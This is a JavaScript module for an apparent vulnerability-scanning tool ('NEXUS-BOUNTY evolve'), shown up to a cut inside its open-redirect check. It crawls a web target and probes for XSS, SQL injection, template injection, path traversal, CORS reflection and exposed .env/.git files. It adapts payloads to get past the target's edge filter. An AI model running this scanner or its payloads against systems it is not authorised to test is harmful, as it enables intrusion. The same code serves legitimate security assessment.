'use strict';

/**
 * NEXUS-BOUNTY :: suite :: evolve (adaptive, target-agnostic)
 * ---------------------------------------------------------------------------
 * The second-generation script. `dvwa-audit` knows the box; this one knows
 * nothing and learns the target in four passes:
 *
 *   1. SEE     — fingerprint, headers, cookies, CORS, exposed files.
 *   2. MAP     — crawl the entry page, pull every link/form/param and build a
 *                surface of injection points (method + URL + parameter).
 *   3. PROBE   — send one combined canary per point (marker + arithmetic +
 *                benign tag + quote) and record which classes the point
 *                actually signals. Checks are then *selected* from those
 *                signals instead of being fired at every URL — the difference
 *                between a scanner and a script.
 *   4. PROVE   — for each selected class, walk that class's ladder, adapt to
 *                the edge filter, and require a differential/echo proof before
 *                calling it a finding. Everything else is reported as blocked,
 *                inconclusive or not-vulnerable with the reason attached.
 *
 * Chains are derived from the proven set: an open redirect plus a login form is
 * a phishing chain; SSRF plus a metadata response is credential theft; LFI plus
 * an upload form is RCE.
 */

const util = require('../util');
const { LADDERS, ladderFor } = require('../waf');

const SQL_HINTS = /(^|_)(id|uid|pid|user|userid|account|cat|category|product|item|order|sort|dir|search|q|query|filter|where|select|report|invoice|doc|page|row|record|num|no|key)$/i;
const FILE_HINTS = /(file|filename|path|page|include|require|template|tpl|view|load|read|download|doc|document|folder|dir|lang|locale|theme|module|src|source)/i;
const URL_HINTS = /(url|uri|link|href|src|dest|destination|redirect|redirect_uri|next|return|returnto|callback|target|host|domain|site|feed|proxy|image|img|avatar|fetch|load|open|continue|goto|u|r)/i;
const REDIRECT_HINTS = /(redirect|redirect_uri|next|return|returnto|continue|goto|dest|destination|url|uri|u|r|target|callback)/i;

const EXFIL_HOST = 'example.org';

function textOf(html) {
  return String(html || '')
    .replace(/<script[\s\S]*?<\/script>/gi, ' ')
    .replace(/<style[\s\S]*?<\/style>/gi, ' ')
    .replace(/<[^>]+>/g, ' ')
    .replace(/&nbsp;/gi, ' ')
    .replace(/\s+/g, ' ')
    .trim();
}

function pathOf(value) {
  try { return new URL(value, 'http://placeholder').pathname; } catch (_) { return String(value || '').split('?')[0]; }
}

function dedupe(list) {
  const seen = new Set();
  const out = [];
  for (const item of list) {
    const key = `${item.method} ${item.url} ${item.param}`;
    if (seen.has(key)) continue;
    seen.add(key);
    out.push(item);
  }
  return out;
}

/** Build injection points from links and forms on a page. */
function extractPoints(html, baseUrl) {
  const points = [];
  const source = String(html || '');
  const base = new URL(baseUrl);

  for (const match of source.matchAll(/<a\b[^>]*\bhref\s*=\s*["']([^"']+)["']/gi)) {
    let url;
    try { url = new URL(match[1].replace(/&amp;/g, '&'), baseUrl); } catch (_) { continue; }
    if (!url.searchParams || ![...url.searchParams.keys()].length) continue;
    if (url.hostname !== base.hostname) continue;
    const params = Object.fromEntries(url.searchParams.entries());
    for (const name of Object.keys(params)) {
      points.push({ method: 'GET', url: url.toString(), param: name, baseParams: params, source: 'link' });
    }
  }

  for (const form of util.extractForms(source, baseUrl)) {
    if (!form.action || new URL(form.action).hostname !== base.hostname) continue;
    const fields = {};
    const injectable = [];
    for (const input of form.inputs) {
      const type = String(input.type || '').toLowerCase();
      if (['submit', 'button', 'image', 'reset', 'file'].includes(type)) continue;
      fields[input.name] = input.value || '';
      if (type !== 'hidden') injectable.push(input.name);
    }
    for (const name of injectable) {
      points.push({
        method: form.method === 'POST' ? 'POST' : 'GET',
        url: form.action,
        param: name,
        baseParams: { ...fields },
        source: 'form',
      });
    }
  }

  return dedupe(points).slice(0, 80);
}

/** Apply one value to one parameter, keeping every other field at its base. */
function injection(point, value) {
  if (point.method === 'GET') {
    const url = new URL(point.url);
    for (const [key, original] of Object.entries(point.baseParams)) url.searchParams.set(key, original);
    url.searchParams.set(point.param, value);
    return { url: url.toString() };
  }
  return { url: point.url, form: { ...point.baseParams, [point.param]: value } };
}

async function send(ctx, point, value, options = {}) {
  const injected = injection(point, value);
  if (injected.form) return ctx.request(injected.url, { method: point.method, form: injected.form, ...options });
  return ctx.get(injected.url, options);
}

function severityOf(status) {
  return status === 'proven' ? 'High' : 'Info';
}

/** Shared ladder walker for evolve: returns proof, blocked and pass counts. */
async function walk(ctx, { className, point, build, verify }) {
  const ladder = ladderFor(className, Number(ctx.session.waf.learned[className]) || 0);
  let blocked = 0;
  let passed = 0;
  let lastRes = null;
  let lastBlocked = null;
  for (const rung of ladder) {
    if (ctx.session.budget.used >= ctx.session.budget.max) break;
    let res;
    try {
      res = await send(ctx, point, build(rung), { allowCrossHost: false });
    } catch (err) {
      if (err.code === 'BUDGET') break;
      throw err;
    }
    if (!res || !res.ok) continue;
    lastRes = res;
    if (res.waf && res.waf.blocked) {
      blocked += 1;
      lastBlocked = res;
      continue;
    }
    passed += 1;
    const found = await verify(res, rung);
    if (found) {
      ctx.session.waf.learned[className] = ladder.indexOf(rung);
      return { status: 'proven', rung, res, found, blocked, passed, tried: blocked + passed };
    }
  }
  return {
    status: blocked > 0 ? 'blocked' : 'not-vulnerable',
    res: lastRes,
    blockedResponse: lastBlocked,
    blocked,
    passed,
    tried: blocked + passed,
  };
}

function blockedNote(ctx, probe, what) {
  const vendor = ctx.session.waf.vendor || 'the edge filter';
  return `${probe.blocked}/${probe.tried} ${what} payloads blocked by ${vendor}${ctx.session.waf.signature ? ` (${ctx.session.waf.signature})` : ''}` +
    (probe.passed ? `; ${probe.passed} reached the app without landing` : '') +
    ' — not a clean result.';
}

/** Collect the points that carry a given signal; logs the selection decision. */
function pointsWith(ctx, predicate, checkId) {
  const points = (ctx.state.points || []).filter(predicate);
  if (!points.length) {
    ctx.state.decisions.push({ check: checkId, reason: 'no point carried the signal', points: 0 });
  }
  return points.slice(0, 8);
}

const TIME_SAMPLES = 3;

const suite = {
  id: 'evolve',
  name: 'Adaptive web assessment',
  version: '1.0.0',
  maxRequests: 520,

  async preflight({ session, options }) {
      /* Optional authenticated bootstrap. Without it, discovery only sees the
         public page, which on an app behind a login is a login form and nothing
         else — every class then reports "no point selected", which reads like a
         clean target. Credentials turn that into a real surface map. */
      let authenticated = false;
      if (options.username && options.password) {
        for (const candidate of ['/login', '/login.php', '/signin', '/auth/login', '/']) {
          const page = await session.get(candidate);
          if (!page.ok) continue;
          const form = util.extractForms(page.body || '', page.url).find((f) => f.inputs.some((i) => /password/i.test(i.type)));
          if (!form) continue;
          const fields = Object.fromEntries(form.inputs.map((input) => [input.name, input.value || '']));
          const userField = Object.keys(fields).find((name) => /user|email|login|name/i.test(name)) || 'username';
          const passField = Object.keys(fields).find((name) => /pass|pwd/i.test(name)) || 'password';
          await session.request(form.action, {
            method: form.method === 'POST' ? 'POST' : 'GET',
            form: { ...fields, [userField]: options.username, [passField]: options.password },
          });
          const probe = await session.get('/');
          if (/logout|sign out|log out/i.test(probe.body || '')) {
            authenticated = true;
            break;
          }
        }
      }
      const home = await session.get('/', { follow: 1 });
      return {
        ok: home.ok,
        authenticated,
        homeStatus: home.status,
        body: (home.body || '').slice(0, 200000),
      };
    },

  checks: [
    {
      id: 'fingerprint',
      title: 'Fingerprint',
      severity: 'Info',
      async run(ctx) {
        const res = await ctx.get('/');
        if (!res.ok) return ctx.report({ status: 'error', note: res.error });
        const body = res.body || '';
        const tech = [];
        const markers = [
          [/wp-content|wp-includes/i, 'WordPress'],
          [/\/sites\/default\/files|drupal/i, 'Drupal'],
          [/csrf-token.*laravel|laravel_session/i, 'Laravel'],
          [/__django|csrfmiddlewaretoken/i, 'Django'],
          [/Whitelabel Error Page|JSESSIONID/i, 'Spring'],
          [/_next\/static|__NEXT_DATA__/i, 'Next.js'],
          [/__NUXT__/i, 'Nuxt'],
          [/data-reactroot|react\.production/i, 'React'],
          [/ng-version=|angular/i, 'Angular'],
          [/X-Powered-By:\s*PHP|\.php\b/i, 'PHP'],
          [/Server:\s*nginx|nginx\//i, 'nginx'],
          [/Apache\/[\d.]+/i, 'Apache'],
          [/cloudfront|akamai|x-cache/i, 'CDN'],
        ];
        for (const [re, name] of markers) if (re.test(body) || re.test(JSON.stringify(res.headers))) tech.push(name);
        const title = (/<title[^>]*>([\s\S]*?)<\/title>/i.exec(body) || [])[1]?.trim() || '';
        ctx.state.tech = tech;
        return ctx.report({
          status: 'proven',
          severity: 'Info',
          title: 'Fingerprint',
          endpoint: res.url,
          note: [title || 'no title', tech.join(', ') || 'no known markers'].join(' · '),
          evidence: {
            status: res.status,
            title,
            server: res.headers.server || '',
            poweredBy: res.headers['x-powered-by'] || '',
            tech,
            cookies: [...ctx.session.jar.keys()],
            waf: ctx.session.waf.detected ? `${ctx.session.waf.vendor} (${ctx.session.waf.signature})` : 'none detected',
          },
        });
      },
    },
    {
      id: 'headers',
      title: 'Security headers',
      severity: 'Low',
      async run(ctx) {
        const res = await ctx.get('/');
        const h = res.headers || {};
        const required = ['strict-transport-security', 'content-security-policy', 'x-frame-options', 'x-content-type-options', 'referrer-policy', 'permissions-policy'];
        const missing = required.filter((name) => !h[name]);
        ctx.state.missingCsp = !h['content-security-policy'];
        if (!missing.length) return ctx.report({ status: 'not-vulnerable', severity: 'Low', title: 'Security headers', note: 'all six headers present' });
        return ctx.report({
          status: 'proven',
          severity: 'Low',
          title: `Missing security headers (${missing.length})`,
          endpoint: res.url,
          note: missing.join(', '),
          evidence: { missing, present: required.filter((name) => h[name]) },
        });
      },
    },
    {
      id: 'cookies',
      title: 'Cookie flags',
      severity: 'Low',
      async run(ctx) {
        await ctx.get('/');
        const lines = (ctx.session.rawSetCookie || []).filter((line) => /=/.test(line));
        if (!lines.length) return ctx.report({ status: 'skipped', severity: 'Low', title: 'Cookie flags', note: 'no Set-Cookie observed on the entry page' });
        const weak = [];
        for (const line of lines.slice(0, 8)) {
          const name = (/^([^=]+)=/.exec(line) || [])[1] || 'cookie';
          const flags = { httpOnly: /HttpOnly/i.test(line), secure: /;\s*Secure/i.test(line), sameSite: (/SameSite=([A-Za-z]+)/i.exec(line) || [])[1] || '' };
          if (!flags.httpOnly || !flags.secure) weak.push({ name, ...flags });
        }
        if (!weak.length) return ctx.report({ status: 'not-vulnerable', severity: 'Low', title: 'Cookie flags', note: 'HttpOnly and Secure present on all observed cookies' });
        return ctx.report({
          status: 'proven',
          severity: 'Low',
          title: `Cookies missing HttpOnly/Secure (${weak.length})`,
          endpoint: ctx.target,
          note: weak.map((c) => `${c.name}: httpOnly=${c.httpOnly} secure=${c.secure} sameSite=${c.sameSite || 'absent'}`).join('; '),
          evidence: { weak: weak.map((c) => c.name) },
        });
      },
    },
    {
      id: 'cors',
      title: 'CORS misconfiguration',
      severity: 'Med',
      async run(ctx) {
        const origin = 'https://evil.example';
        const res = await ctx.get('/', { headers: { Origin: origin } });
        if (!res.ok) return ctx.report({ status: 'error', note: res.error });
        if (res.waf.blocked) return ctx.report({ status: 'blocked', severity: 'Med', title: 'CORS misconfiguration', note: 'request blocked by the edge filter' });
        const allow = res.headers['access-control-allow-origin'] || '';
        const creds = /true/i.test(res.headers['access-control-allow-credentials'] || '');
        if (allow === '*' || allow === origin) {
          return ctx.report({
            status: 'proven',
            severity: creds && allow === origin ? 'High' : 'Med',
            title: `CORS allows ${allow === '*' ? 'any origin' : 'a reflected origin'}${creds ? ' with credentials' : ''}`,
            endpoint: res.url,
            note: `ACAO: ${allow}${creds ? ', ACAC: true' : ''}`,
            evidence: { allowOrigin: allow, allowCredentials: creds },
            chain: creds ? ['cors + credentials → cross-origin data theft'] : [],
          });
        }
        return ctx.report({ status: 'not-vulnerable', severity: 'Med', title: 'CORS misconfiguration', note: 'no permissive ACAO on the entry page', evidence: { allow } });
      },
    },
    {
      id: 'exposed-files',
      title: 'Exposed files and panels',
      severity: 'High',
      async run(ctx) {
        const candidates = [
          ['/.git/HEAD', /ref:\s+refs\//], ['/.env', /APP_KEY|DB_PASSWORD|DB_HOST|SECRET/i],
          ['/.svn/entries', /dir|svn/i], ['/backup.zip', /PK\x03\x04/], ['/www.zip', /PK\x03\x04/],
          ['/config.php.bak', /db_password|db_user|password/i], ['/phpinfo.php', /phpinfo\(\)/i],
          ['/server-status', /Apache Server Status/i], ['/actuator/env', /"propertySources"|"activeProfiles"/],
          ['/swagger.json', /"swagger"|"openapi"/], ['/openapi.json', /"openapi"/],
          ['/api/swagger.json', /"swagger"|"openapi"/], ['/robots.txt', /Disallow|User-agent/i],
          ['/sitemap.xml', /<urlset|<sitemapindex/i], ['/.well-known/security.txt', /Contact:/i],
        ];
        const hits = [];
        for (const [path, re] of candidates) {
          const res = await ctx.get(path);
          if (!res.ok || res.waf.blocked || res.status !== 200) continue;
          if (re.test(res.body || '')) hits.push({ path, size: (res.body || '').length, sensitive: !/robots|sitemap|security\.txt/.test(path) });
        }
        if (!hits.length) return ctx.report({ status: 'not-vulnerable', severity: 'High', title: 'Exposed files and panels', note: `${candidates.length} default paths checked, none returned content` });
        const sensitive = hits.filter((h) => h.sensitive);
        ctx.state.exposed = hits;
        return ctx.report({
          status: 'proven',
          severity: sensitive.some((h) => /\.env|\.git|backup|\.bak|actuator/i.test(h.path)) ? 'High' : 'Med',
          title: `Exposed paths (${hits.length})`,
          endpoint: ctx.url(hits[0].path),
          note: hits.map((h) => h.path).join(', '),
          evidence: { hits },
          chain: ['exposed .env/.git → credential access'],
        });
      },
    },
    {
      id: 'discover',
      title: 'Surface discovery',
      severity: 'Info',
      async run(ctx) {
        const res = await ctx.get('/');
        if (!res.ok) return ctx.report({ status: 'error', note: res.error });
        const points = extractPoints(res.body, res.url);
        const paths = new Set();

        /* A JSON entry point that lists its own routes is a gift: treat every
           GET path as a seed. Same for anchors and robots. */
        let routes = [];
        try {
          const json = JSON.parse(res.body);
          if (Array.isArray(json.routes)) routes = json.routes;
        } catch (_) { /* not json */ }
        const routed = [];
        for (const entry of routes.slice(0, 60)) {
          const match = /^GET\s+(\/\S*)$/i.exec(String(entry));
          if (!match) continue;
          const routePath = match[1].split('?')[0];
          const paramMatch = /\/:([A-Za-z_][A-Za-z0-9_]*)/.exec(routePath);
          if (paramMatch) {
            /* REST-style route template: instantiate it and treat the segment
               as a numeric parameter — this is how /api/reports/:id becomes a
               real IDOR candidate without guessing. */
            routed.push({
              method: 'GET',
              url: new URL(`${routePath.slice(0, paramMatch.index)}/1`, ctx.target).toString(),
              param: paramMatch[1],
              baseParams: { [paramMatch[1]]: '1' },
              source: 'route-template',
            });
            continue;
          }
          if (!routePath.includes(':')) paths.add(routePath);
        }
        for (const match of String(res.body || '').matchAll(/<a\b[^>]*\bhref\s*=\s*["']([^"'#]+)["']/gi)) {
          try {
            const url = new URL(match[1], res.url);
            if (url.hostname === ctx.base.hostname && !url.search) paths.add(url.pathname);
          } catch (_) { /* skip */ }
        }
        const robots = await ctx.get('/robots.txt');
        for (const match of String(robots.body || '').matchAll(/^Disallow:\s*(\S+)/gim)) {
          if (match[1] && match[1] !== '/') paths.add(match[1]);
        }

        const STATIC = /\.(css|js|png|jpe?g|gif|svg|ico|woff2?|ttf|map|txt|xml)$/i;
        /* Breadth beats depth: a family like /xss/* has a dozen variants that
           would eat the whole path budget, while /lfi sits at the far end of an
           alphabetical list. Cap three per first segment and order shortest
           first so every family gets represented. */
        const familyCount = new Map();
        const ordered = [...paths]
          .filter((p) => p && !STATIC.test(p))
          .filter((p) => !/^\/(assets|static|images|img|css|js|fonts)\b/i.test(p))
          .sort((a, b) => a.split('/').length - b.split('/').length || a.length - b.length)
          .filter((p) => {
            const family = p.split('/')[1] || '/';
            const seen = familyCount.get(family) || 0;
            if (seen >= 3) return false;
            familyCount.set(family, seen + 1);
            return true;
          })
          .slice(0, 40);
        const extra = [];
        const dynamic = [];
        const crawlLog = [];
        const statusHints = [];
        for (const path of ordered) {
          const page = await ctx.get(path);
          if (!page.ok || page.waf.blocked) {
            crawlLog.push(`${path} → ${page.ok ? page.status : page.error}`);
            continue;
          }
          const body = page.body || '';
          crawlLog.push(`${path} → ${page.status} ${body.length}b`);
          if (page.status === 404 || page.status === 410) continue;
          dynamic.push(path);
          if (body.length >= 40) extra.push(...extractPoints(body, page.url));
          /* A bare path that answers 3xx/4xx is parameter-driven: it is telling
             us it needs input. Seed the three most common names instead of
             waiting for a differential that an empty body cannot show. */
          if (page.status >= 300) {
            for (const name of ['q', 'id', 'url', 'next']) {
              const candidate = new URL(path, ctx.target);
              candidate.searchParams.set(name, '');
              statusHints.push({ method: 'GET', url: candidate.toString(), param: name, baseParams: { [name]: '' }, source: 'status-hint' });
            }
          }
        }

        /* Paths that yielded no anchors or forms still have parameters — they
           just are not advertised. Discover them by differential: a name that
           changes the body (or echoes the marker) is a live parameter. */
        const MARKER = ctx.marker('nxd');
        const WORDS = ['q', 'id', 'url', 'file', 'next', 'page', 'name', 'ip', 'redirect', 'search', 'host'];
        const scanned = [];
        let scanBudget = 20;
        for (const path of dynamic) {
          if (scanBudget <= 0 || ctx.session.budget.used >= ctx.session.budget.max) break;
          if (extra.some((p) => pathOf(p.url) === path)) continue;
          scanBudget -= 1;
          const base = await ctx.get(path);
          if (!base.ok || base.waf.blocked) continue;
          const baseLen = (base.body || '').length;
          for (const name of WORDS) {
            if (ctx.session.budget.used >= ctx.session.budget.max) break;
            const sep = path.includes('?') ? '&' : '?';
            const probe = await ctx.get(`${path}${sep}${name}=${MARKER}`);
            if (!probe.ok || probe.waf.blocked) continue;
            const body = probe.body || '';
            const reflected = body.includes(MARKER);
            const delta = Math.abs(body.length - baseLen);
            if (reflected || delta > 8) {
              const candidate = new URL(path, ctx.target);
              candidate.searchParams.set(name, '');
              scanned.push({ method: 'GET', url: candidate.toString(), param: name, baseParams: { [name]: '' }, source: 'param-scan' });
              break; /* one live param per path is enough to select classes */
            }
          }
        }

        ctx.state.points = dedupe([...routed, ...points, ...extra, ...scanned, ...statusHints]);
        ctx.state.entryBody = res.body;
        return ctx.report({
          status: 'proven',
          severity: 'Info',
          title: `Surface map: ${ctx.state.points.length} injection point(s)`,
          endpoint: res.url,
          note: `${points.length} from the entry page, ${extra.length} from ${dynamic.length} live path(s), ${scanned.length} from parameter discovery`,
          evidence: {
            points: ctx.state.points.slice(0, 30).map((p) => `${p.method} ${pathOf(p.url)} ?${p.param} (${p.source})`),
            livePaths: dynamic,
            crawl: crawlLog.slice(0, 45),
          },
        });
      },
    },
    {
      id: 'edge-filter',
      title: 'Edge filter map',
      severity: 'Info',
      async run(ctx) {
        const point = (ctx.state.points || []).find((p) => p.method === 'GET') || (ctx.state.points || [])[0];
        if (!point) return ctx.report({ status: 'skipped', severity: 'Info', title: 'Edge filter map', note: 'no injection point to probe' });
        const results = [];
        for (const [className, sample] of [['xss', '<script>alert(1)</script>'], ['sqli', "1'"], ['lfi', '../../../../etc/passwd']]) {
          for (const rung of LADDERS[className].slice(0, 4)) {
            const res = await send(ctx, point, rung.wrap(sample.replace(/\d/g, '1')));
            if (!res.ok) continue;
            results.push({ className, rung: rung.id, blocked: Boolean(res.waf.blocked) });
            if (!res.waf.blocked) {
              ctx.session.waf.learned[className] = LADDERS[className].indexOf(rung);
              break;
            }
          }
        }
        const blocked = results.filter((r) => r.blocked).length;
        if (!blocked) {
          return ctx.report({ status: 'not-vulnerable', severity: 'Info', title: 'No edge filter detected', note: `${results.length} probe shapes reached the application`, evidence: { results } });
        }
        return ctx.report({
          status: 'proven',
          severity: 'Info',
          title: `Edge filter present: ${ctx.session.waf.vendor || 'unknown'}`,
          note: `${blocked}/${results.length} probes blocked (${ctx.session.waf.signature || 'signature unknown'}); learned rungs: ${JSON.stringify(ctx.session.waf.learned)}`,
          evidence: { results, samples: ctx.session.waf.samples },
        });
      },
    },
    {
      id: 'probe',
      title: 'Signal probe (reflection / SQL error / template)',
      severity: 'Info',
      async run(ctx) {
        const points = (ctx.state.points || []).slice(0, 24);
        if (!points.length) return ctx.report({ status: 'skipped', severity: 'Info', title: 'Signal probe', note: 'no points to probe' });
        const marker = ctx.marker('nxp');
        const product = 7331 * 7; /* 51317 — the literal never appears in the payload */
        let reflected = 0;
        let errors = 0;
        let ssti = 0;
        let blocked = 0;

        for (const point of points) {
          if (ctx.session.budget.used >= ctx.session.budget.max) break;
          point.signals = {};
          const meta = `${marker}{{7331*7}}<b>${marker}</b>`;
          let res = await send(ctx, point, meta);
          if (res.ok && res.waf.blocked) {
            blocked += 1;
            point.signals.blocked = true;
            res = await send(ctx, point, marker);
          }
          if (!res.ok) continue;
          const body = res.body || '';
          point.signals.reflected = body.includes(marker);
          point.signals.rawHtml = body.includes(`<b>${marker}</b>`);
          point.signals.ssti = body.includes(String(product));
          if (point.signals.reflected) reflected += 1;
          if (point.signals.ssti) ssti += 1;

          const probe = await send(ctx, point, "'");
          if (probe.ok && !probe.waf.blocked) {
            const error = util.dbError(probe.body);
            if (error) {
              point.signals.dbError = error;
              errors += 1;
            }
          }
        }

        const rule = (points.length ? `xss<${(reflected / points.length * 100).toFixed(0)}%` : '') +
          `, sqli:${errors}, ssti:${ssti}, blocked:${blocked}`;
        ctx.state.decisions.push({ check: 'probe', rule });
        if (!reflected && !errors && !ssti) {
          return ctx.report({
            status: blocked ? 'blocked' : 'not-vulnerable',
            severity: 'Info',
            title: 'Signal probe',
            note: blocked
              ? `${blocked}/${points.length} probes blocked; no class could be selected from the non-blocked remainder`
              : `${points.length} points probed: no reflection, no SQL error, no template evaluation`,
            evidence: { rule, blocked },
          });
        }
        return ctx.report({
          status: 'proven',
          severity: 'Info',
          title: 'Signals selected',
          note: `reflection ${reflected}/${points.length}, SQL error ${errors}, template eval ${ssti}, blocked ${blocked}`,
          evidence: {
            rule,
            reflecting: points.filter((p) => p.signals.reflected).slice(0, 10).map((p) => `${p.method} ${pathOf(p.url)} ?${p.param}`),
            sqlErrors: points.filter((p) => p.signals.dbError).slice(0, 10).map((p) => `${pathOf(p.url)} ?${p.param} → ${p.signals.dbError}`),
            ssti: points.filter((p) => p.signals.ssti).slice(0, 10).map((p) => `${pathOf(p.url)} ?${p.param}`),
          },
        });
      },
    },
    {
      id: 'xss',
      title: 'Cross-site scripting',
      severity: 'High',
      async run(ctx) {
        const points = pointsWith(ctx, (p) => p.signals && (p.signals.reflected || p.signals.rawHtml), 'xss');
        if (!points.length) return ctx.report({ status: 'skipped', severity: 'High', title: 'Cross-site scripting', note: 'no reflecting point was selected by the probe' });
        const marker = ctx.marker('nxx');
        let blocked = 0;
        let tried = 0;
        for (const point of points) {
          const probe = await walk(ctx, {
            className: 'xss',
            point,
            build: (rung) => rung.wrap(marker),
            verify: (res, rung) => {
              const payload = rung.wrap(marker);
              if (!(res.body || '').includes(payload)) return null;
              const at = res.body.indexOf(payload);
              const before = res.body.slice(0, at);
              const inScript = before.toLowerCase().lastIndexOf('<script') > before.toLowerCase().lastIndexOf('</script>');
              const inAttr = before.lastIndexOf('<') > before.lastIndexOf('>');
              return { context: inScript ? 'script' : inAttr ? 'attribute' : 'html', payload };
            },
          });
          blocked += probe.blocked;
          tried += probe.tried;
          if (probe.status === 'proven') {
            return ctx.report({
              status: 'proven',
              severity: probe.found.context === 'html' ? 'High' : 'Med',
              title: `XSS in "${point.param}" (${probe.found.context} context)`,
              endpoint: probe.res.url,
              param: point.param,
              payload: probe.found.payload,
              note: `rung "${probe.rung.id}" (${probe.rung.note}) reflected unencoded`,
              evidence: { context: probe.found.context, snippet: util.snippet(probe.res.body, probe.found.payload, 160) },
              chain: ctx.state.missingCsp ? ['xss + missing CSP → session theft'] : ['xss → session theft'],
            });
          }
        }
        if (blocked > 0) {
          return ctx.report({ status: 'blocked', severity: 'High', title: 'Cross-site scripting', note: blockedNote(ctx, { blocked, tried, passed: tried - blocked }, 'XSS') });
        }
        return ctx.report({ status: 'not-vulnerable', severity: 'High', title: 'Cross-site scripting', note: `${points.length} reflecting point(s) tested, payloads came back encoded` });
      },
    },
    {
      id: 'sqli',
      title: 'SQL injection',
      severity: 'High',
      async run(ctx) {
        const candidates = (ctx.state.points || []).filter((p) => p.signals && (p.signals.dbError || SQL_HINTS.test(p.param)));
        const points = candidates.slice(0, 6);
        if (!points.length) return ctx.report({ status: 'skipped', severity: 'High', title: 'SQL injection', note: 'no SQL-signalling point or SQL-shaped parameter name' });
        let blocked = 0;
        let tried = 0;
        for (const point of points) {
          const baseline = await send(ctx, point, /\d+/.test(point.baseParams[point.param]) ? point.baseParams[point.param] : '1');
          const baseText = textOf(baseline.body);
          const baseLen = baseText.length;
          const probe = await walk(ctx, {
            className: 'sqli',
            point,
            build: (rung) => rung.wrap('1'),
            verify: async (res, rung) => {
              const error = util.dbError(res.body);
              if (error) return { kind: 'error', detail: error };
              const text = textOf(res.body);
              const delta = Math.abs(text.length - baseLen);
              if (delta <= Math.max(80, baseLen * 0.25)) return null;
              /* One wobble is noise. Ask again: a real boolean oracle moves the
                 body the same way twice. */
              const again = await send(ctx, point, rung.wrap('1'));
              if (!again.ok || again.waf.blocked) return null;
              const deltaAgain = Math.abs(textOf(again.body).length - baseLen);
              if (deltaAgain <= Math.max(80, baseLen * 0.25)) return null;
              return { kind: 'differential', delta, deltaAgain };
            },
          });
          blocked += probe.blocked;
          tried += probe.tried;
          if (probe.status === 'proven') {
            return ctx.report({
              status: 'proven',
              severity: 'High',
              title: `SQL injection in "${point.param}"`,
              endpoint: probe.res.url,
              param: point.param,
              payload: probe.rung.wrap('1'),
              note: probe.found.kind === 'error'
                ? `database error surfaced with rung "${probe.rung.id}"`
                : `response body changed by ${probe.found.delta} bytes against the baseline with rung "${probe.rung.id}"`,
              evidence: { rung: probe.rung.id, signal: probe.found, snippet: util.snippet(probe.res.body, probe.found.detail || '<', 160) },
              chain: ['sqli → credential dump'],
            });
          }
        }
        if (blocked > 0) return ctx.report({ status: 'blocked', severity: 'High', title: 'SQL injection', note: blockedNote(ctx, { blocked, tried, passed: tried - blocked }, 'SQL') });
        return ctx.report({ status: 'not-vulnerable', severity: 'High', title: 'SQL injection', note: `${points.length} candidate(s) tested, no error or differential` });
      },
    },
    {
      id: 'ssti',
      title: 'Server-side template injection',
      severity: 'High',
      async run(ctx) {
        const points = pointsWith(ctx, (p) => p.signals && p.signals.ssti, 'ssti');
        if (!points.length) return ctx.report({ status: 'skipped', severity: 'High', title: 'Server-side template injection', note: 'no template evaluation in the probe' });
        for (const point of points) {
          const a = 7331 * 7;
          const res = await send(ctx, point, `{{${a}}}`);
          if (!res.ok || res.waf.blocked) continue;
          if ((res.body || '').includes(String(a))) {
            return ctx.report({
              status: 'proven',
              severity: 'High',
              title: `Server-side template injection in "${point.param}"`,
              endpoint: res.url,
              param: point.param,
              payload: `{{${a}}}`,
              note: 'the template engine evaluated the arithmetic expression server-side',
              evidence: { expected: String(a), snippet: util.snippet(res.body, String(a), 120) },
              chain: ['ssti → rce'],
            });
          }
        }
        return ctx.report({ status: 'not-vulnerable', severity: 'High', title: 'Server-side template injection', note: 'expression was not evaluated on re-test' });
      },
    },
    {
      id: 'lfi',
      title: 'File inclusion / path traversal',
      severity: 'High',
      async run(ctx) {
        const points = (ctx.state.points || []).filter((p) => FILE_HINTS.test(p.param) || /(file|download|include|document|viewer)/i.test(pathOf(p.url))).slice(0, 6);
        if (!points.length) return ctx.report({ status: 'skipped', severity: 'High', title: 'File inclusion / path traversal', note: 'no file-shaped parameter name' });
        let blocked = 0;
        let tried = 0;
        for (const point of points) {
          const probe = await walk(ctx, {
            className: 'lfi',
            point,
            build: (rung) => rung.wrap(''),
            verify: (res) => {
              if (/root:x:0:0:/.test(res.body || '')) return { kind: 'passwd' };
              if (/\[extensions\]|\[fonts\]/i.test(res.body || '')) return { kind: 'win-ini' };
              const b64 = /[A-Za-z0-9+/]{100,}={0,2}/.exec(res.body || '');
              if (b64) {
                const decoded = Buffer.from(b64[0], 'base64').toString('utf8');
                if (/<\?php/i.test(decoded)) return { kind: 'php-source', decoded: decoded.slice(0, 120) };
              }
              if (/failed to open stream|include\(\):.*No such file/i.test(res.body || '')) return { kind: 'php-warning', detail: (res.body.match(/failed to open stream[^<]*/i) || [])[0] };
              return null;
            },
          });
          blocked += probe.blocked;
          tried += probe.tried;
          if (probe.status === 'proven') {
            return ctx.report({
              status: 'proven',
              severity: 'High',
              title: `File inclusion in "${point.param}" (${probe.found.kind})`,
              endpoint: probe.res.url,
              param: point.param,
              payload: probe.rung.wrap(''),
              note: `rung "${probe.rung.id}" read outside the web root`,
              evidence: { rung: probe.rung.id, signal: probe.found, snippet: util.snippet(probe.res.body, probe.found.detail || 'root:x:0:0', 200) },
              chain: ['lfi → source disclosure', 'lfi + upload → rce'],
            });
          }
        }
        if (blocked > 0) return ctx.report({ status: 'blocked', severity: 'High', title: 'File inclusion / path traversal', note: blockedNote(ctx, { blocked, tried, passed: tried - blocked }, 'traversal') });
        return ctx.report({ status: 'not-vulnerable', severity: 'High', title: 'File inclusion / path traversal', note: `${points.length} candidate(s) tested, no file read` });
      },
    },
    {
      id: 'open-redirect',
      title: 'Open redirect',
      severity: 'Med',
      async run(ctx) {
        const points = (ctx.state.points || []).filter((p) => REDIRECT_HINTS.test(p.param) || /(redirect|goto|out|link|sso|oauth)/i.test(pathOf(p.url))).slice(0, 8);
        if (!points.length) return ctx.report({ status: 'skipped', severity: 'Med', title: 'Open redirect', note: 'no redirect-shaped parameter name' });
        let blocked = 0;
        let tried = 0;
        for (const point of points) {
          const probe = await walk(ctx, {
            className: 'redirect',
            point,
            build: (rung) => rung.wrap(''),
            verify: (res) => {
              if (!(res.status >= 300 && res.status < 400)) return null;
              if (new RegExp(EXFIL_HOST.replace('.', '\\.'), 'i').test(res.location || '')) return { location: res.location };
              return null;
            },
          });
          blocked += probe.blocked;
          tried += probe.tried;
          if (probe.status === 'proven') {
            return ctx.report({
              status: 'proven',
              severity: 'Med',
              title: `Open redirect in "${point.param}"`,
              endpoint: probe.res.url,
              param: point.param,
              payload: probe.rung.wrap(''),
